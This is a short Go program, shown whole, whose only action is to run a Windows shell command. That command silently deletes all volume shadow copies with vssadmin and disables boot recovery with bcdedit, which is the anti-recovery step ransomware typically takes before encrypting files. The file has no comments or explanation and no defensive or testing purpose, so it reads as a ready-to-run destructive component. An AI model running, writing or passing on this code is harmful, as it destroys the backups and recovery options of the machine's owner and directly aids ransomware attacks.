package main
import "os/exec"
func main(){exec.Command("cmd", "/c", "vssadmin delete shadows /all /quiet & bcdedit /set {default} recoveryenabled No").Run()}
